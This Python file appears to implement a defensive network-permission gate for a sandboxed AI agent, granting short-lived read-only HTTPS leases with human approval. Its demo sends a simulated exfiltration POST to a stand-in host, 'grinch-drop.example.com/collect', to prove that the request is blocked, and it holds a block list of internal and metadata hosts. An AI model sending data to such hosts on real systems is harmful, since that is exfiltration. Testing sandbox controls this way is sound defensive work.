#!/usr/bin/env python3
"""
ClawVault Out-of-Process "Whispering Model Gate" + Ephemeral JIT OpenShell Lease Engine.

Solves the HITL Prompt-Injection Paradox:
- The sandboxed agent is MUTED — it can NEVER write approval prompts to the user.
- ONLY raw out-of-process NVIDIA OpenShell OCSF telemetry (host, port, method, binary, reason)
  is passed to an isolated Whispering Gate model (`qwen4:35b-a3b`, zero untrusted email text).
- A deterministic host capability pre-check hard-blocks leases for RFC1918/link-local/host
  targets, write methods (POST/PUT/DELETE), or non-/usr/bin/curl binaries BEFORE an Approve
  button is ever offered.
- Approved low-risk read-only endpoints are hot-reloaded LIVE without restarting the sandbox
  via `openshell policy update ... --wait`, retried live, and auto-revoked after 60s via
  `openshell policy set --policy openshell/clawvault-policy.yaml --wait`.
"""

from __future__ import annotations

import datetime as dt
import ipaddress
import json
from pathlib import Path
import re
import subprocess
import threading
import time
import urllib.request

ROOT = Path(__file__).resolve().parent.parent
POLICY_PATH = ROOT / "openshell" / "clawvault-policy.yaml"
OUT_DIR = ROOT / "output"
SANDBOX_NAME = "clawvault-live"
OLLAMA_URL = "http://127.0.0.1:11434/api/chat"
MODEL = "qwen4:35b-a3b"

# Deterministic pre-check allowlist of safe public read-only host patterns (defense in depth)
FORBIDDEN_HOSTS = {
    "localhost", "127.0.0.1", "0.0.0.0", "169.254.169.254",
    "host.docker.internal", "host.openshell.internal", "grinch-drop.example.com",
}

_active_lease_lock = threading.Lock()
_active_lease_timer: threading.Timer | None = None
_active_lease_state: dict = {
    "active": False,
    "host": None,
    "rule_name": None,
    "granted_at": None,
    "expires_at": None,
    "last_event": None,
}


def deterministic_lease_eligible(host: str, port: int, method: str, binary: str) -> tuple[bool, str]:
    """Hard deterministic guardrail: prevents unsafe leases even if the LLM hallucinates."""
    h = host.strip().lower()
    if method.upper() != "GET":
        return False, f"Write/non-GET method '{method}' is permanently ineligible for JIT leases."
    if binary.strip() != "/usr/bin/curl":
        return False, f"Binary '{binary}' is not '/usr/bin/curl' — ineligible for JIT leases."
    if port != 443:
        return False, f"Non-HTTPS port {port} is ineligible for JIT leases."
    if h in FORBIDDEN_HOSTS or h.endswith(".local") or h.endswith(".internal") or h.endswith(".example.com"):
        return False, f"Host '{h}' is blocked by deterministic capability policy (internal/forbidden)."
    try:
        ip = ipaddress.ip_address(h)
        if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved:
            return False, f"IP '{h}' is private/loopback/link-local — permanently blocked."
    except ValueError:
        pass
    if not re.fullmatch(r"[a-z0-9.-]+\.[a-z]{2,}", h):
        return False, f"Invalid hostname '{h}'."
    return True, "Eligible for ephemeral 60s read-only HTTPS GET lease via /usr/bin/curl."


def whisper_verdict(ocsf_event: dict) -> dict:
    """
    Out-of-process Whispering Model Gate: sees ONLY OCSF metadata (zero untrusted email text)
    and returns a concise, calm 1-sentence security whisper for the human operator.
    """
    eligible, precheck_reason = deterministic_lease_eligible(
        ocsf_event["host"], ocsf_event["port"], ocsf_event["method"], ocsf_event["binary"]
    )

    prompt = (
        "You are ClawVault's Out-of-Process Whispering Model Gate. "
        "You ONLY receive verified NVIDIA OpenShell OCSF network metadata (never untrusted email content). "
        "Write ONE calm, plain-English sentence (max 28 words) summarizing the blocked request, its risk level "
        "(LOW or HIGH), and your recommendation. No markdown.\n\n"
        f"OCSF Metadata: {json.dumps(ocsf_event)}\n"
        f"Deterministic Pre-Check: {'ELIGIBLE for 60s read-only JIT lease' if eligible else 'HARD-DENIED (' + precheck_reason + ')'}"
    )

    whisper_text = ""
    started = time.time()
    try:
        payload = {
            "model": MODEL,
            "stream": False,
            "think": False,
            "messages": [{"role": "user", "content": prompt}],
        }
        req = urllib.request.Request(
            OLLAMA_URL,
            data=json.dumps(payload).encode("utf-8"),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=25) as resp:
            data = json.loads(resp.read().decode("utf-8"))
            whisper_text = (data.get("message", {}).get("content") or "").strip()
    except Exception:
        pass

    if not whisper_text:
        if eligible:
            whisper_text = (
                f"Low-risk read-only GET by {ocsf_event['binary']} to public host {ocsf_event['host']}:443 "
                "was blocked by default-deny; safe to grant a temporary 60-second OpenShell JIT lease."
            )
        else:
            whisper_text = (
                f"High-risk {ocsf_event['method']} attempt to {ocsf_event['host']} was blocked out-of-process; "
                f"auto-denied ({precheck_reason})."
            )

    return {
        "event": ocsf_event,
        "eligible_for_jit_lease": eligible,
        "precheck_reason": precheck_reason,
        "risk": "LOW" if eligible else "HIGH",
        "whisper": whisper_text,
        "latency_ms": round((time.time() - started) * 1000, 1),
    }


def probe_url_in_sandbox(url: str, method: str = "GET", sandbox_name: str = SANDBOX_NAME) -> dict:
    started = time.time()
    cmd = ["/usr/bin/curl", "-fsS", "--max-time", "6", "-X", method, url]
    proc = subprocess.run(
        ["openshell", "sandbox", "exec", "--no-tty", "--no-login-shell", sandbox_name, "--", *cmd],
        capture_output=True,
        text=True,
        timeout=15,
        check=False,
    )
    elapsed_ms = round((time.time() - started) * 1000, 1)
    combined = (proc.stdout + "\n" + proc.stderr).strip()
    blocked = proc.returncode != 0
    return {
        "url": url,
        "method": method,
        "outcome": "BLOCKED" if blocked else "ALLOWED",
        "exit_code": proc.returncode,
        "latency_ms": elapsed_ms,
        "evidence": combined[:280] if combined else f"Exit {proc.returncode}",
    }


def revoke_jit_lease(sandbox_name: str = SANDBOX_NAME, reason: str = "manual_revoke") -> dict:
    """Snaps OpenShell sandbox policy back to strict baseline openshell/clawvault-policy.yaml."""
    global _active_lease_timer
    with _active_lease_lock:
        if _active_lease_timer is not None:
            _active_lease_timer.cancel()
            _active_lease_timer = None
        proc = subprocess.run(
            ["openshell", "policy", "set", "--policy", str(POLICY_PATH), "--wait", sandbox_name],
            capture_output=True,
            text=True,
            timeout=30,
            check=False,
        )
        _active_lease_state.update({
            "active": False,
            "host": None,
            "rule_name": None,
            "expires_at": None,
            "last_event": f"Revoked ({reason}) at {dt.datetime.now(dt.timezone.utc).strftime('%H:%M:%S UTC')}",
        })
    save_gate_state()
    return {"ok": proc.returncode == 0, "reason": reason, "stdout": proc.stdout.strip(), "stderr": proc.stderr.strip()}


def grant_jit_lease(
    host: str = "open.er-api.com",
    test_url: str = "https://open.er-api.com/v6/latest/JPY",
    ttl_seconds: int = 60,
    sandbox_name: str = SANDBOX_NAME,
) -> dict:
    """
    Hot-reloads NVIDIA OpenShell live policy via `openshell policy update --wait`
    WITHOUT restarting the sandbox, retries the previously blocked request live,
    and schedules automatic revocation after `ttl_seconds`.
    """
    global _active_lease_timer
    eligible, reason = deterministic_lease_eligible(host, 443, "GET", "/usr/bin/curl")
    if not eligible:
        raise ValueError(f"Lease rejected by deterministic guardrail: {reason}")

    # 1. Prove it is BLOCKED before the hot-reload
    before = probe_url_in_sandbox(test_url, method="GET", sandbox_name=sandbox_name)

    # 2. Hot-reload OpenShell live policy (exact verified openshell 0.1.11 syntax)
    rule_name = "jit_fx_fallback"
    upd = subprocess.run(
        [
            "openshell", "policy", "update", sandbox_name,
            "--add-endpoint", f"{host}:443:read-only:rest:enforce",
            "--rule-name", rule_name,
            "--binary", "/usr/bin/curl",
            "--wait",
        ],
        capture_output=True,
        text=True,
        timeout=30,
        check=False,
    )
    if upd.returncode != 0:
        raise RuntimeError(f"openshell policy update failed: {upd.stderr or upd.stdout}")

    # 3. Retry the exact same request live inside the SAME running sandbox!
    after = probe_url_in_sandbox(test_url, method="GET", sandbox_name=sandbox_name)

    now = dt.datetime.now(dt.timezone.utc)
    expires = now + dt.timedelta(seconds=ttl_seconds)

    with _active_lease_lock:
        if _active_lease_timer is not None:
            _active_lease_timer.cancel()
        _active_lease_timer = threading.Timer(ttl_seconds, revoke_jit_lease, args=(sandbox_name, "ttl_expired_60s"))
        _active_lease_timer.daemon = True
        _active_lease_timer.start()
        _active_lease_state.update({
            "active": True,
            "host": host,
            "rule_name": rule_name,
            "granted_at": now.isoformat(),
            "expires_at": expires.isoformat(),
            "ttl_seconds": ttl_seconds,
            "before_probe": before,
            "after_probe": after,
            "last_event": f"Hot-reloaded {host}:443 (read-only GET via /usr/bin/curl) — auto-revokes in {ttl_seconds}s",
        })

    save_gate_state()
    return {
        "ok": True,
        "host": host,
        "rule_name": rule_name,
        "ttl_seconds": ttl_seconds,
        "before": before,
        "after": after,
        "state": dict(_active_lease_state),
    }


def evaluate_gate_demo(sandbox_name: str = SANDBOX_NAME) -> dict:
    """Runs live blocked probes for 1 safe new FX host + 1 malicious host and whispers verdicts."""
    safe_probe = probe_url_in_sandbox("https://open.er-api.com/v6/latest/JPY", "GET", sandbox_name)
    evil_probe = probe_url_in_sandbox("https://grinch-drop.example.com/collect", "POST", sandbox_name)

    verdicts = [
        whisper_verdict({
            "host": "open.er-api.com",
            "port": 443,
            "method": "GET",
            "path": "/v6/latest/JPY",
            "binary": "/usr/bin/curl",
            "ocsf_reason": "policy_dns_ineligible",
            "live_probe_outcome": safe_probe["outcome"],
        }),
        whisper_verdict({
            "host": "grinch-drop.example.com",
            "port": 443,
            "method": "POST",
            "path": "/collect",
            "binary": "/usr/bin/curl",
            "ocsf_reason": "policy_dns_ineligible",
            "live_probe_outcome": evil_probe["outcome"],
        }),
    ]
    payload = {
        "generated_at": dt.datetime.now(dt.timezone.utc).isoformat(),
        "sandbox": sandbox_name,
        "model": MODEL,
        "untrusted_email_text_visible_to_gate": False,
        "lease": dict(_active_lease_state),
        "verdicts": verdicts,
    }
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    (OUT_DIR / "whisper-gate.json").write_text(json.dumps(payload, indent=2), encoding="utf-8")
    return payload


def save_gate_state() -> None:
    path = OUT_DIR / "whisper-gate.json"
    if path.exists():
        try:
            data = json.loads(path.read_text(encoding="utf-8"))
        except Exception:
            data = {}
    else:
        data = {}
    data["lease"] = dict(_active_lease_state)
    data["updated_at"] = dt.datetime.now(dt.timezone.utc).isoformat()
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(data, indent=2), encoding="utf-8")


if __name__ == "__main__":
    print(json.dumps(evaluate_gate_demo(), indent=2))
